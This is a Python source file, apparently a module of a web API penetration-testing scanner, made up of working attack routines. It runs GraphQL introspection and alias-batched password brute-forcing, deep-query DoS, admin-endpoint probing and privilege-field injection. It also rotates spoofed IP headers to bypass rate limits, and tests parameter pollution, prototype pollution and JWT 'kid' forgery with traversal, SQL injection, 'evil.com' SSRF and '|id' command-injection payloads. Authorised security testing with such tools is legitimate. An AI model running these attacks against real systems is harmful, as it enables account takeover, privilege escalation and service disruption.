#!/usr/bin/env python3
"""
api_advanced.py - Advanced API Attack Module

Covers:
- GraphQL introspection abuse & schema extraction
- GraphQL batching / alias brute-force (rate limit bypass)
- GraphQL deep query DoS
- Broken Function Level Authorization (admin endpoint access)
- Broken Object Property Level Auth (BOPLA / field injection on PATCH)
- Excessive Data Exposure (response field harvesting)
- Rate Limit Bypass (header rotation, body padding)
- HTTP Parameter Pollution (HPP)
- JWT kid Header Injection (path traversal, SQLi)
- API versioning / legacy endpoint abuse
- Prototype Pollution
"""

import requests
import json
import sys
import time
import re
import base64
import hmac
import hashlib
from urllib.parse import urljoin, urlparse, urlencode
from typing import List, Dict, Optional
from concurrent.futures import ThreadPoolExecutor

try:
    from modules._differential import probe_reachable, unreachable_report
except ImportError:  # direct execution from modules/
    from _differential import probe_reachable, unreachable_report

requests.packages.urllib3.disable_warnings()

FINDINGS = []

def finding(severity, title, url, detail, evidence=""):
    f = {"module": "api_advanced", "severity": severity, "title": title,
         "url": url, "detail": detail, "evidence": evidence[:500]}
    FINDINGS.append(f)
    color = {"CRITICAL": "\033[1;31m", "HIGH": "\033[0;31m",
             "MEDIUM": "\033[0;33m", "LOW": "\033[0;34m"}.get(severity, "")
    print(f"{color}[{severity}]\033[0m {title}")
    print(f"   {url}")
    if evidence:
        print(f"   {evidence[:150]}")


# ─────────────────────────────────────────────────────────
# GraphQL — Discovery & Introspection
# ─────────────────────────────────────────────────────────

GQL_PATHS = ["/graphql", "/api/graphql", "/gql", "/query",
             "/v1/graphql", "/v2/graphql", "/api/query", "/graphiql"]

INTROSPECTION_QUERY = '''
{
  __schema {
    types {
      name
      kind
      fields {
        name
        type { name kind ofType { name kind } }
        args { name type { name } }
      }
    }
    queryType { name }
    mutationType { name }
    subscriptionType { name }
  }
}
'''

TYPENAME_PROBE = '{"query":"{__typename}"}'

def find_graphql(base_url: str, session: requests.Session) -> List[str]:
    """Discover GraphQL endpoints."""
    found = []
    for path in GQL_PATHS:
        url = urljoin(base_url, path)
        try:
            r = session.post(url, data=TYPENAME_PROBE,
                             headers={"Content-Type": "application/json"},
                             verify=False, timeout=8)
            if '"__typename"' in r.text or '"data"' in r.text or '"errors"' in r.text:
                found.append(url)
                print(f"   \033[1;32m[GQL]\033[0m Found endpoint: {url}")
        except Exception:
            pass
    return found


def run_graphql_introspection(gql_url: str, session: requests.Session) -> Optional[Dict]:
    """Extract full GraphQL schema via introspection."""
    payload = json.dumps({"query": INTROSPECTION_QUERY})
    try:
        r = session.post(gql_url, data=payload,
                         headers={"Content-Type": "application/json"},
                         verify=False, timeout=15)
        data = r.json()
        if "data" in data and "__schema" in data.get("data", {}):
            schema = data["data"]["__schema"]
            types = [t["name"] for t in schema.get("types", [])
                     if not t["name"].startswith("__")]
            finding("HIGH", "GraphQL introspection enabled — full schema exposed",
                    gql_url, f"Extracted {len(types)} types",
                    f"Types: {', '.join(types[:20])}")
            return schema

        # Introspection blocked — try field suggestion
        elif "errors" in data:
            # Field suggestion trick
            suggestion_probe = json.dumps({"query": "{usersz}"})
            r2 = session.post(gql_url, data=suggestion_probe,
                              headers={"Content-Type": "application/json"},
                              verify=False, timeout=8)
            sugg = re.findall(r'Did you mean "([^"]+)"', r2.text)
            if sugg:
                finding("MEDIUM", "GraphQL field suggestion leaks schema (introspection disabled)",
                        gql_url, "Field suggestions reveal real type names", str(sugg))
    except Exception:
        pass
    return None


def graphql_find_sensitive_queries(gql_url: str, schema: Dict, session: requests.Session):
    """Look for sensitive operations in extracted schema."""
    if not schema:
        return

    sensitive_keywords = [
        "password", "secret", "token", "key", "admin", "internal",
        "private", "credential", "auth", "permission", "role",
        "wallet", "balance", "seed", "mnemonic", "transfer",
    ]

    for type_obj in schema.get("types", []):
        type_name = type_obj.get("name", "")
        for field in (type_obj.get("fields") or []):
            field_name = field.get("name", "")
            full = f"{type_name}.{field_name}".lower()
            for kw in sensitive_keywords:
                if kw in full:
                    finding("HIGH", f"GraphQL sensitive field: {type_name}.{field_name}",
                            gql_url, f"Keyword '{kw}' in field name", full)


# ─────────────────────────────────────────────────────────
# GraphQL Batching Attack (Rate Limit Bypass)
# ─────────────────────────────────────────────────────────

def graphql_batch_bruteforce(gql_url: str, session: requests.Session,
                              username: str = "admin", batch_size: int = 50):
    """Bypass rate limiting via GraphQL alias batching."""
    passwords = ["admin", "password", "123456", "admin123", "letmein",
                 "qwerty", "password1", "Password1", "Admin@123"]

    aliases = []
    for i, pwd in enumerate(passwords[:batch_size]):
        aliases.append(
            f'a{i}: login(input: {{username: "{username}", password: "{pwd}"}}) '
            f'{{ token userId }}'
        )

    batch_query = json.dumps({"query": "{ " + " ".join(aliases) + " }"})
    try:
        r = session.post(gql_url, data=batch_query,
                         headers={"Content-Type": "application/json"},
                         verify=False, timeout=15)
        data = r.json().get("data", {})
        for key, val in data.items():
            if val and val.get("token"):
                idx = int(key[1:])
                finding("CRITICAL", "GraphQL batch brute-force: login succeeded",
                        gql_url, f"Password: {passwords[idx]}",
                        f"Token: {val['token'][:60]}")
        # Even if no login, check if rate limit was NOT hit
        if r.status_code == 200 and len(data) > 1:
            finding("MEDIUM", "GraphQL batch aliasing bypasses rate limiting",
                    gql_url, f"Sent {len(aliases)} queries in one request",
                    f"Server responded to all without throttling")
    except Exception:
        pass


def graphql_deep_query_dos(gql_url: str, session: requests.Session, depth: int = 20):
    """Probe for query depth / complexity limits."""
    # Build deeply nested query
    nested = "{ id " + ("posts { id " * depth) + "}" * depth + " }"
    payload = json.dumps({"query": nested})
    try:
        start = time.time()
        r = session.post(gql_url, data=payload,
                         headers={"Content-Type": "application/json"},
                         verify=False, timeout=30)
        elapsed = time.time() - start
        if elapsed > 5 and r.status_code == 200:
            finding("MEDIUM", f"GraphQL no query depth limit (depth={depth})",
                    gql_url, f"Deep query took {elapsed:.1f}s — no complexity guard",
                    r.text[:200])
        elif r.status_code == 500:
            finding("LOW", "GraphQL deep query caused server error",
                    gql_url, f"depth={depth} → HTTP 500", r.text[:200])
    except requests.Timeout:
        finding("MEDIUM", "GraphQL deep query caused timeout — no depth limit",
                gql_url, f"depth={depth}", "Request timed out")
    except Exception:
        pass


# ─────────────────────────────────────────────────────────
# Broken Function Level Authorization
# ─────────────────────────────────────────────────────────

ADMIN_PATHS = [
    "/admin", "/api/admin", "/api/v1/admin", "/api/v2/admin",
    "/api/admin/users", "/api/admin/settings", "/api/admin/config",
    "/api/admin/logs", "/api/admin/stats", "/api/admin/dashboard",
    "/management", "/manager", "/supervisor", "/superuser",
    "/api/internal", "/internal/api", "/api/private",
    "/api/users/all", "/api/all-users",
    "/api/debug", "/debug", "/api/health/details",
    "/api/v1/users?admin=true",
]

# Observability and docs endpoints are handled by framework_misconfig /
# credential_exposure with their own calibrated severities; calling them
# "admin access" produced CRITICAL false positives.
OBSERVABILITY_PATHS = [
    "/api/metrics", "/metrics", "/actuator", "/actuator/env",
    "/actuator/health", "/actuator/info", "/actuator/mappings",
    "/swagger-ui.html", "/swagger-ui/", "/api-docs", "/openapi.json",
]


def _json_response(response):
    ctype = (response.headers.get("Content-Type") or "").lower()
    return "json" in ctype or (response.text or "").lstrip().startswith(("{", "["))


def test_broken_function_auth(base_url: str, session: requests.Session,
                               user_session: Optional[requests.Session] = None):
    """Test admin/internal endpoints with user-level token."""
    print(f"\033[1;35m[*] Broken function auth: {base_url}\033[0m")

    for path in ADMIN_PATHS:
        url = urljoin(base_url, path)
        try:
            # BFLA needs a *user* session to compare against; without one this
            # is just an unauthenticated request.
            if user_session is not None:
                r = user_session.get(url, verify=False, timeout=8)
                if r.status_code in [200, 201] and _json_response(r):
                    body = r.text
                    indicators = ["admin", "settings", "config", "log",
                                  "token", "secret", "password"]
                    if any(ind in body.lower() for ind in indicators) and len(body) > 50:
                        finding("HIGH", f"Broken function auth: {path}",
                                url, "Admin/internal endpoint accessible with user token",
                                body[:300])

            r_unauth = session.get(url, verify=False, timeout=8)
            if (r_unauth.status_code in [200, 201] and _json_response(r_unauth)
                    and len(r_unauth.text) > 50):
                finding("CRITICAL", f"Unauthenticated admin access: {path}",
                        url, "No auth required for admin endpoint",
                        r_unauth.text[:300])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# BOPLA / Excessive Data Exposure
# ─────────────────────────────────────────────────────────

SENSITIVE_FIELDS = [
    "password", "password_hash", "hashed_password", "pwd",
    "secret", "api_key", "apikey", "token", "access_token",
    "refresh_token", "private_key", "mnemonic", "seed_phrase",
    "ssn", "social_security", "credit_card", "card_number",
    "is_admin", "is_staff", "is_superuser", "role",
    "internal_notes", "admin_notes", "2fa_secret", "totp_secret",
]

def test_excessive_data_exposure(url: str, session: requests.Session):
    """Check API responses for fields that shouldn't be exposed."""
    try:
        r = session.get(url, verify=False, timeout=10)
        try:
            data = r.json()
        except Exception:
            return

        # Flatten JSON for field inspection
        def flatten(d, prefix=""):
            keys = []
            if isinstance(d, dict):
                for k, v in d.items():
                    keys.append((prefix + k).lower())
                    keys.extend(flatten(v, prefix + k + "."))
            elif isinstance(d, list):
                for item in d[:3]:
                    keys.extend(flatten(item, prefix))
            return keys

        all_keys = flatten(data)
        for sf in SENSITIVE_FIELDS:
            matches = [k for k in all_keys if sf in k]
            if matches:
                finding("HIGH", f"Excessive data exposure: sensitive field '{sf}'",
                        url, f"Field '{matches[0]}' found in response",
                        str(data)[:300])
    except Exception:
        pass


def test_bopla(url: str, session: requests.Session, own_id: int = 1):
    """Test BOPLA on PATCH/PUT endpoints — inject fields user shouldn't set."""
    privilege_fields = {
        "is_admin": True,
        "role": "admin",
        "subscription": "enterprise",
        "balance": 99999,
        "credit": 99999,
        "email_verified": True,
        "phone_verified": True,
        "account_type": "premium",
        "permissions": ["*"],
        "can_withdraw": True,
    }

    for field, value in privilege_fields.items():
        try:
            r = session.patch(url, json={field: value},
                              headers={"Content-Type": "application/json"},
                              verify=False, timeout=8)
            if r.status_code in [200, 201]:
                resp_data = r.text
                if str(value).lower() in resp_data.lower() or field in resp_data.lower():
                    finding("HIGH", f"BOPLA: server accepted {field}={value}",
                            url, f"PATCH with {{'{field}': {value}}} accepted",
                            resp_data[:300])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Rate Limit Bypass
# ─────────────────────────────────────────────────────────

RATE_LIMIT_HEADERS = [
    "X-Forwarded-For",
    "X-Real-IP",
    "X-Originating-IP",
    "X-Remote-IP",
    "X-Remote-Addr",
    "X-Client-IP",
    "CF-Connecting-IP",
    "True-Client-IP",
    "X-Cluster-Client-IP",
    "Fastly-Client-IP",
]

def test_rate_limit_bypass(url: str, session: requests.Session, attempts: int = 20):
    """Test rate limit bypass by rotating IP headers."""
    print(f"\033[1;35m[*] Rate limit bypass: {url}\033[0m")
    # First, detect if there's a rate limit
    blocked_after = None
    for i in range(attempts + 5):
        try:
            r = session.post(url, json={"email": "test@test.com", "password": "wrong"},
                             verify=False, timeout=5)
            if r.status_code in [429, 423] or "too many" in r.text.lower():
                blocked_after = i
                break
        except Exception:
            pass

    if not blocked_after:
        return  # No rate limit detected

    # Now try bypasses
    for header in RATE_LIMIT_HEADERS:
        consecutive_ok = 0
        for i in range(blocked_after + 10):
            fake_ip = f"10.{i//256}.{i%256}.1"
            try:
                r = session.post(url, json={"email": "test@test.com", "password": "wrong"},
                                 headers={header: fake_ip},
                                 verify=False, timeout=5)
                if r.status_code not in [429, 423]:
                    consecutive_ok += 1
                else:
                    break
            except Exception:
                break

        if consecutive_ok > blocked_after:
            finding("HIGH", f"Rate limit bypass via {header}",
                    url, f"{header}: <rotating IPs>",
                    f"Made {consecutive_ok} requests past limit without throttle")
            break


# ─────────────────────────────────────────────────────────
# HTTP Parameter Pollution (HPP)
# ─────────────────────────────────────────────────────────

def test_hpp(url: str, session: requests.Session):
    """Test HTTP Parameter Pollution."""
    # Test duplicate GET params
    hpp_cases = [
        ("?id=1&id=2", "duplicate GET param"),
        ("?id[]=1&id[]=2", "array param"),
        ("?id=1%26id=2", "encoded ampersand"),
    ]

    for suffix, label in hpp_cases:
        try:
            r = session.get(url + suffix, verify=False, timeout=8)
            if r.status_code == 200 and len(r.text) > 50:
                # Check if it returned data for id=2 (unexpected value)
                if "2" in r.text:
                    finding("LOW", f"HPP: {label} accepted",
                            url + suffix, suffix, r.text[:200])
        except Exception:
            pass

    # JSON duplicate keys
    try:
        import io
        raw = b'{"id":1,"role":"user","id":2,"role":"admin"}'
        r = session.post(url, data=raw,
                         headers={"Content-Type": "application/json"},
                         verify=False, timeout=8)
        if "admin" in r.text.lower():
            finding("HIGH", "HPP via JSON duplicate keys: role escalation",
                    url, '{"id":1,"role":"user","id":2,"role":"admin"}',
                    r.text[:300])
    except Exception:
        pass


# ─────────────────────────────────────────────────────────
# JWT kid Header Injection
# ─────────────────────────────────────────────────────────

def _b64url_encode(b: bytes) -> str:
    return base64.urlsafe_b64encode(b).rstrip(b"=").decode()

def _b64url_decode(s: str) -> bytes:
    s += "=" * (-len(s) % 4)
    return base64.urlsafe_b64decode(s)

def craft_jwt_kid_injection(original_token: str, kid_payload: str, hmac_secret: str = "") -> str:
    """Craft a JWT with a malicious 'kid' header parameter."""
    parts = original_token.split(".")
    if len(parts) != 3:
        return original_token

    header = json.loads(_b64url_decode(parts[0]))
    header["kid"] = kid_payload
    if not hmac_secret:
        header["alg"] = "HS256"

    new_header = _b64url_encode(json.dumps(header, separators=(",", ":")).encode())
    msg = f"{new_header}.{parts[1]}".encode()
    # Sign with empty string (file:///dev/null trick)
    sig = hmac.new(hmac_secret.encode(), msg, hashlib.sha256).digest()
    return f"{new_header}.{parts[1]}.{_b64url_encode(sig)}"


KID_PAYLOADS = [
    # Path traversal to empty file
    ("../../dev/null", ""),
    ("/dev/null", ""),
    # SQLi
    ("x' UNION SELECT 'secret'-- -", "secret"),
    # SSRF
    ("https://evil.com/key", ""),
    # Command injection
    ("|id", ""),
]

def test_jwt_kid(url: str, token: str, session: requests.Session):
    """Test JWT kid header injection variants."""
    for kid, secret in KID_PAYLOADS:
        forged = craft_jwt_kid_injection(token, kid, secret)
        try:
            r = session.get(url, headers={"Authorization": f"Bearer {forged}"},
                            verify=False, timeout=8)
            # If we get a valid authenticated response, kid injection worked
            if r.status_code == 200 and r.text != "":
                baseline = session.get(url, verify=False, timeout=8)
                if r.status_code == baseline.status_code and len(r.text) > 50:
                    finding("CRITICAL", f"JWT kid injection: {kid[:40]}",
                            url, f"kid={kid}", r.text[:300])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Prototype Pollution
# ─────────────────────────────────────────────────────────

PROTO_PAYLOADS = [
    {"__proto__": {"isAdmin": True}},
    {"__proto__": {"role": "admin"}},
    {"constructor": {"prototype": {"isAdmin": True}}},
    {"__proto__[isAdmin]": "true"},
]

PROTO_QS_PAYLOADS = [
    "?__proto__[isAdmin]=true",
    "?constructor[prototype][isAdmin]=true",
    "?__proto__.isAdmin=true",
]

def test_prototype_pollution(url: str, session: requests.Session):
    """Test for server-side prototype pollution (Node.js)."""
    for payload in PROTO_PAYLOADS:
        try:
            r = session.post(url, json=payload,
                             headers={"Content-Type": "application/json"},
                             verify=False, timeout=8)
            if r.status_code in [200, 201]:
                resp = r.text.lower()
                if "admin" in resp or "isadmin" in resp or "\"true\"" in resp:
                    finding("HIGH", "Potential prototype pollution (server-side)",
                            url, json.dumps(payload), r.text[:300])
        except Exception:
            pass

    for qs in PROTO_QS_PAYLOADS:
        try:
            r = session.get(url + qs, verify=False, timeout=8)
            if r.status_code == 200 and "admin" in r.text.lower():
                finding("HIGH", f"Prototype pollution via query string",
                        url + qs, qs, r.text[:200])
        except Exception:
            pass


# ─────────────────────────────────────────────────────────
# Clickjacking
# ─────────────────────────────────────────────────────────

def test_clickjacking(url: str, session: requests.Session):
    """Check for missing clickjacking protection headers."""
    try:
        r = session.get(url, verify=False, timeout=8)
        xfo = r.headers.get("X-Frame-Options", "")
        csp = r.headers.get("Content-Security-Policy", "")
        has_frame_guard = (
            xfo.lower() in ["deny", "sameorigin"] or
            "frame-ancestors" in csp.lower()
        )
        if not has_frame_guard and r.status_code == 200:
            finding("LOW", "Missing clickjacking protection headers",
                    url, "No X-Frame-Options or CSP frame-ancestors",
                    f"X-Frame-Options: {xfo or 'absent'} | CSP: {csp[:80] or 'absent'}")
    except Exception:
        pass


# ─────────────────────────────────────────────────────────
# Main runner
# ─────────────────────────────────────────────────────────

def run(targets: List[str], auth_token: str = None, jwt_token: str = None,
        own_id: int = 1):
    session = requests.Session()
    session.headers.update({"User-Agent": "Mozilla/5.0 (Pentest; RedTeam/1.0)"})
    if auth_token:
        session.headers["Authorization"] = f"Bearer {auth_token}"

    for target in targets:
        ok, reason = probe_reachable(session, target)
        if not ok:
            unreachable_report(__name__, target, reason)
            continue

        print(f"\n\033[1;35m[*] Advanced API → {target}\033[0m")

        # GraphQL
        gql_endpoints = find_graphql(target, session)
        for gql_url in gql_endpoints:
            schema = run_graphql_introspection(gql_url, session)
            graphql_find_sensitive_queries(gql_url, schema, session)
            graphql_batch_bruteforce(gql_url, session)
            graphql_deep_query_dos(gql_url, session)

        # REST API tests
        test_broken_function_auth(target, session)
        test_excessive_data_exposure(target, session)
        test_bopla(target, session, own_id)
        test_rate_limit_bypass(urljoin(target, "/api/auth/login"), session)
        test_hpp(target, session)
        test_prototype_pollution(target, session)
        test_clickjacking(target, session)

        if jwt_token:
            test_jwt_kid(target, jwt_token, session)

    return FINDINGS


if __name__ == "__main__":
    targets = sys.argv[1:] or ["http://localhost:8080"]
    results = run(targets)
    print(f"\n[+] {len(results)} findings")
